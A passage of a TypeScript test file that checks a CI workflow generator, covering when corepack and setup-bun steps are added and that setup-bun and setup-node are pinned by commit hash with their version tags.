      install: ["bun install --frozen-lockfile"],
      start: "bun run dev",
    },
  });

  // Red: drop the corepack step.
  it("enables corepack before the refresh wherever refresh starts the app", () => {
    for (const j of [jobs(withApp).refresh, jobs(withApp).check]) {
      expect(corepack(j)).toHaveLength(1);
      const at = (f: (s: Job["steps"][number]) => boolean) =>
        j.steps.findIndex(f);
      expect(at((s) => s.run === "corepack enable")).toBeLessThan(
        at((s) => s.name === "Refresh the repo's flows"),
      );
      expect(bun(j)).toEqual([]);
    }
  });

  // Red: drop the setup-bun step.
  it("sets up bun when app.json's commands use it", () => {
    for (const j of [jobs(bunApp).refresh, jobs(bunApp).check]) {
      expect(bun(j)).toHaveLength(1);
      expect(corepack(j)).toHaveLength(1);
    }
  });
  // By commit in the job that can push, the tag beside it for a
  // reader. Red when it goes back to a tag a release can move.
  it("pins setup-bun by commit, naming its tag", () => {
    expect(bunApp).toContain(
      "uses: oven-sh/setup-bun@0c5077e51419868618aeaa5fe8019c62421857d6 # v2.2.0",
    );
    expect(bunApp).not.toMatch(/setup-bun@v\d/);
  });
  // Red when either job's setup-node goes back to a tag.
  it("pins setup-node by commit in every job, naming its tag", () => {
    for (const y of [push, bunApp]) {
      expect(
        y.match(/actions\/setup-node@\S+.*/g),
        "the refresh, deliver and check jobs",
      ).toEqual(
        Array(3).fill(
          "actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020 # v4.4.0",
        ),
      );
    }
  });

  it("adds neither when no app is started", () => {
    const deployApp = ciWorkflow({
      version: "0.2.0",
      trigger: { deployment: "Production" },
      route: "pr",
      app: { ...app, start: "bun run dev" },
    });
    for (const y of [push, deployApp])
      for (const j of [jobs(y).refresh, jobs(y).check]) {
        expect(corepack(j)).toEqual([]);
        expect(bun(j)).toEqual([]);
      }
  });
});
